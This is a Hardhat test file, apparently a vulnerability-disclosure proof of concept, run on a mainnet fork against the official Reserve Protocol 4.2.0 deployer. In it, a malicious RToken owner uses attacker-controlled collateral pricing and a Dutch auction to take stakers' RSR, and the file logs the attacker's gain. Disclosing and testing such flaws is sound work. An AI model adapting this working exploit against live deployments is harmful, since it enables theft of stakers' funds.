import hre, { ethers } from 'hardhat'
import { reset } from '@nomicfoundation/hardhat-network-helpers'
import { SignerWithAddress } from '@nomiclabs/hardhat-ethers/signers'
import { expect } from 'chai'
import { BigNumber, ContractFactory } from 'ethers'
import { forkRpcs } from '#/utils/fork'
import { whileImpersonating } from '#/utils/impersonation'
import { IConfig } from '#/common/configuration'
import { bn, fp } from '#/common/numbers'
import { CollateralStatus, ZERO_ADDRESS } from '#/common/constants'
import {
  ERC20Mock,
  EvilCollateral,
  DeployerP1,
  TestIAssetRegistry,
  TestIBackingManager,
  TestIBasketHandler,
  TestIMain,
  TestIRToken,
  TestIStRSR,
  DutchTrade,
} from '../typechain'

/**
 * MAINNET FORK POC
 * -----------------
 * Same attack as test/PoC-RSR-Extraction.test.ts, but:
 *   1. Calls the official 4.2.0 DeployerP1 already deployed on mainnet
 *      (0x30DB...9b84), rather than a locally-created factory, and verifies
 *      its onchain version string before deployment.
 *   2. Funded with REAL RSR, pulled via impersonation from eUSD's actual
 *      deployed StRSR proxy (not its shared implementation contract, which
 *      holds no balance) -- a large, real, documented RSR balance rather
 *      than a guessed whale address. This only affects this ephemeral local
 *      fork; it has no effect on mainnet or on real eUSD stakers.
 *
 * Purpose: confirm the local-mock PoC's result isn't an artifact of
 * ERC20Mock/ChainlinkMock plumbing -- that it reproduces once the attacker's
 * own RToken instance is wired to the real, live RSR token and a real Gnosis
 * EasyAuction address on a forked copy of mainnet state.
 *
 * IMPORTANT: the fork is pinned immediately after the published 4.2.0
 * upgrade spell block. The test calls the official deployed factory, but
 * intentionally supplies zero registries to test the documented optional
 * registry path (`Registries can be 0 to unset`).
 *
 * REQUIRES: MAINNET_RPC_URL or ALCHEMY_MAINNET_RPC_URL set in .env (any
 * Alchemy/Infura free-tier key works). Not run by default -- see the bottom
 * of this file for how to invoke it on its own.
 */

const RSR_ADDRESS = '0x320623b8E4fF03373931769A31Fc52A4E78B5d70'
const DEPLOYER_ADDRESS = '0x30DBbe1969a357e46b640F1C5276569db4af9b84' // official 4.2.0 mainnet DeployerP1
const FORK_BLOCK = 24944371 // immediately after the 4.2.0 upgrade spell at block 24,944,370
// eUSD's actual deployed StRSR PROXY (holds real staked RSR) -- NOT the
// shared 3.4.0 StRSR implementation contract, which has no balance.
const RSR_WHALE = '0x18ba6e33ceb80f077DEb9260c9111e62f21aE7B8'

describe('[FORK] PoC: malicious RToken owner extracts staker RSR on mainnet fork', () => {
  let owner: SignerWithAddress
  let staker: SignerWithAddress
  let attacker: SignerWithAddress

  let deployer: DeployerP1
  let rsr: ERC20Mock // typed as ERC20Mock purely for the balanceOf/transfer/approve ABI surface
  let assetRegistry: TestIAssetRegistry
  let backingManager: TestIBackingManager
  let basketHandler: TestIBasketHandler
  let rToken: TestIRToken
  let stRSR: TestIStRSR

  let goodToken: ERC20Mock
  let goodColl: EvilCollateral
  let evilToken: ERC20Mock
  let evilColl: EvilCollateral

  const STAKE_AMOUNT = fp('100000')
  const ISSUE_AMOUNT = fp('1000000')

  before(async () => {
    await reset(forkRpcs.mainnet, FORK_BLOCK)
    ;[owner, staker, attacker] = await ethers.getSigners()

    // Use the OFFICIAL 4.2.0 DeployerP1 deployed on Ethereum mainnet.
    // The upgrade spell pins this exact address and checks version() == 4.2.0.
    // This removes the prior PoC's locally-deployed factory/implementation
    // substitution and tests the actual production factory bytecode.
    deployer = <DeployerP1>await ethers.getContractAt('DeployerP1', DEPLOYER_ADDRESS)
    expect(await deployer.version()).to.equal('4.2.0')

    rsr = <ERC20Mock>await ethers.getContractAt('ERC20Mock', RSR_ADDRESS)

    // === Attacker calls the official permissionless factory and explicitly
    // opts out of optional registries (the IDeployer interface documents that
    // registry addresses may be zero). ===
    const config: IConfig = {
      dist: { rTokenDist: bn(4000), rsrDist: bn(6000) },
      minTradeVolume: fp('1e-2'),
      rTokenMaxTradeVolume: fp('1e6'),
      shortFreeze: bn('259200'),
      longFreeze: bn('2592000'),
      rewardRatio: bn('89139297916'),
      unstakingDelay: bn('1209600'),
      withdrawalLeak: fp('0'),
      warmupPeriod: bn('60'),
      reweightable: false,
      enableIssuancePremium: true,
      tradingDelay: bn('0'),
      batchAuctionLength: bn('900'),
      dutchAuctionLength: bn('1800'),
      backingBuffer: fp('0.0001'),
      maxTradeSlippage: fp('0.01'),
      issuanceThrottle: { amtRate: fp('1e6'), pctRate: fp('0.05') },
      redemptionThrottle: { amtRate: fp('2e6'), pctRate: fp('0.1') },
    }

    const receipt = await (
      await deployer.deploy('Attacker RToken', 'EVILR', 'mandate', owner.address, config, {
        assetPluginRegistry: ZERO_ADDRESS,
        daoFeeRegistry: ZERO_ADDRESS,
        versionRegistry: ZERO_ADDRESS,
        trustedFillerRegistry: ZERO_ADDRESS,
      })
    ).wait()
    const createdEvent = receipt.events?.find((e) => e.event === 'RTokenCreated')
    if (!createdEvent?.args) throw new Error('RTokenCreated event not found in deploy() receipt')
    const main: TestIMain = <TestIMain>(
      await ethers.getContractAt('TestIMain', createdEvent.args.main)
    )
    expect(await main.assetPluginRegistry()).to.equal(ZERO_ADDRESS)

    assetRegistry = <TestIAssetRegistry>(
      await ethers.getContractAt('IAssetRegistry', await main.assetRegistry())
    )
    backingManager = <TestIBackingManager>(
      await ethers.getContractAt('TestIBackingManager', await main.backingManager())
    )
    basketHandler = <TestIBasketHandler>(
      await ethers.getContractAt('TestIBasketHandler', await main.basketHandler())
    )
    rToken = <TestIRToken>await ethers.getContractAt('TestIRToken', await main.rToken())
    stRSR = <TestIStRSR>await ethers.getContractAt('TestIStRSR', await main.stRSR())

    // === Same EvilCollateral-based basket setup as the local PoC ===
    const ERC20Factory: ContractFactory = await ethers.getContractFactory('ERC20Mock')
    const EvilCollFactory: ContractFactory = await ethers.getContractFactory('EvilCollateral')

    goodToken = <ERC20Mock>await ERC20Factory.deploy('Good Token', 'GOOD')
    goodColl = <EvilCollateral>(
      await EvilCollFactory.deploy(
        goodToken.address,
        ethers.utils.formatBytes32String('USD'),
        fp('1e6')
      )
    )
    await assetRegistry.connect(owner).register(goodColl.address)
    await basketHandler.connect(owner).setPrimeBasket([goodToken.address], [fp('1')])
    await basketHandler.connect(owner).refreshBasket()

    evilToken = <ERC20Mock>await ERC20Factory.deploy('Evil Backup Token', 'EVIL')
    evilColl = <EvilCollateral>(
      await EvilCollFactory.deploy(
        evilToken.address,
        ethers.utils.formatBytes32String('USD'),
        fp('1e6')
      )
    )
    await assetRegistry.connect(owner).register(evilColl.address)
    await basketHandler
      .connect(owner)
      .setBackupConfig(ethers.utils.formatBytes32String('USD'), 1, [evilToken.address])

    // === Fund `staker` with REAL RSR, impersonating eUSD's real StRSR proxy
    // (a large, documented, real balance) rather than minting a mock ===
    await whileImpersonating(hre, RSR_WHALE, async (signer) => {
      await rsr.connect(signer).transfer(staker.address, STAKE_AMOUNT)
    })
    await rsr.connect(staker).approve(stRSR.address, STAKE_AMOUNT)
    await stRSR.connect(staker).stake(STAKE_AMOUNT)

    await goodToken.connect(owner).mint(owner.address, ISSUE_AMOUNT)
    await goodToken.connect(owner).approve(rToken.address, ISSUE_AMOUNT)

    // BasketHandlerP1 enforces its configured warmupPeriod (60 seconds here)
    // after transitioning from DISABLED to SOUND in refreshBasket().
    // ThrottleLib also starts with zero available issuance: amtRate is an
    // hourly limit, so a full ISSUE_AMOUNT requires one full hour to accrue.
    // Waiting for both constraints avoids weakening the configured throttle.
    await ethers.provider.send('evm_increaseTime', [3601])
    await ethers.provider.send('evm_mine', [])
    expect(await basketHandler.status()).to.equal(CollateralStatus.SOUND)
    expect(await basketHandler.isReady()).to.equal(true)

    await rToken.connect(owner).issue(ISSUE_AMOUNT)
  })

  it('reproduces the RSR extraction against real RSR and freshly-deployed 4.2.0 bytecode', async () => {
    const stRSRRateBefore = await stRSR.exchangeRate()
    const attackerRsrBefore: BigNumber = await rsr.balanceOf(attacker.address)
    const stRSRPoolRsrBefore = await rsr.balanceOf(stRSR.address)

    await goodColl.setStatus(CollateralStatus.DISABLED)
    await goodColl.setPrice(0, 0)

    await evilColl.setPrice(fp('1000'), fp('1000'))

    await basketHandler.refreshBasket()
    await assetRegistry.refresh()
    await ethers.provider.send('evm_increaseTime', [61])
    await ethers.provider.send('evm_mine', [])
    expect(await basketHandler.isReady()).to.equal(true)

    await backingManager.rebalance(0) // TradeKind.DUTCH_AUCTION

    const tradeAddr = await backingManager.trades(rsr.address)
    expect(tradeAddr).to.not.equal(ZERO_ADDRESS)
    const trade = <DutchTrade>await ethers.getContractAt('DutchTrade', tradeAddr)

    const stRSRRateAfterSeizure = await stRSR.exchangeRate()
    expect(stRSRRateAfterSeizure).to.be.lt(stRSRRateBefore)

    await ethers.provider.send('evm_increaseTime', [1750])
    await ethers.provider.send('evm_mine', [])

    const amountIn = await trade.bidAmount(
      await ethers.provider.getBlock('latest').then((b) => b.timestamp)
    )
    const rsrSellAmount = await trade.sellAmount()
    const rsrAsset = await ethers.getContractAt('IAsset', await deployer.rsrAsset())
    const [rsrPriceLow, rsrPriceHigh] = await rsrAsset.price()
    expect(rsrSellAmount).to.be.gt(0)
    expect(amountIn).to.be.gt(0)
    expect(rsrPriceLow).to.be.gt(0)
    await evilToken.connect(attacker).mint(attacker.address, amountIn)
    await evilToken.connect(attacker).approve(trade.address, amountIn)
    await trade.connect(attacker).bid()

    const attackerRsrAfter: BigNumber = await rsr.balanceOf(attacker.address)
    const stRSRPoolRsrAfter = await rsr.balanceOf(stRSR.address)
    const attackerRsrGain = attackerRsrAfter.sub(attackerRsrBefore)
    const stakerRsrLoss = stRSRPoolRsrBefore.sub(stRSRPoolRsrAfter)
    const rsrValueLow = rsrSellAmount.mul(rsrPriceLow).div(fp('1'))

    expect(attackerRsrGain).to.equal(rsrSellAmount)
    expect(stakerRsrLoss).to.be.gte(rsrSellAmount)
    expect(await stRSR.exchangeRate()).to.be.lt(stRSRRateBefore)

    console.log('[ECONOMIC EVIDENCE]', {
      forkBlock: FORK_BLOCK,
      officialDeployer: DEPLOYER_ADDRESS,
      attackerRsrGain: ethers.utils.formatUnits(attackerRsrGain, 18),
      stakerRsrLoss: ethers.utils.formatUnits(stakerRsrLoss, 18),
      evilTokenPaid: ethers.utils.formatUnits(amountIn, 18),
      evilTokenExternalMarketValue: 'unpriced; no independent market or liquidity exists in this PoC',
      evilTokenProtocolQuote: '1000 USD per token (attacker-controlled mock quote)',
      rsrOraclePriceLow: ethers.utils.formatUnits(rsrPriceLow, 18),
      rsrOraclePriceHigh: ethers.utils.formatUnits(rsrPriceHigh, 18),
      grossRsrValueUsdLow: ethers.utils.formatUnits(rsrValueLow, 18),
    })
  })
})

/**
 * To run only this file (it's slow and needs an RPC key, so it's kept out of
 * the default `yarn test:integration` sweep unless you want it there):
 *
 *   MAINNET_RPC_URL=<your Alchemy/Infura URL> \
 *     yarn hardhat test test/integration/PoC-RSR-Extraction-Fork.test.ts
 */
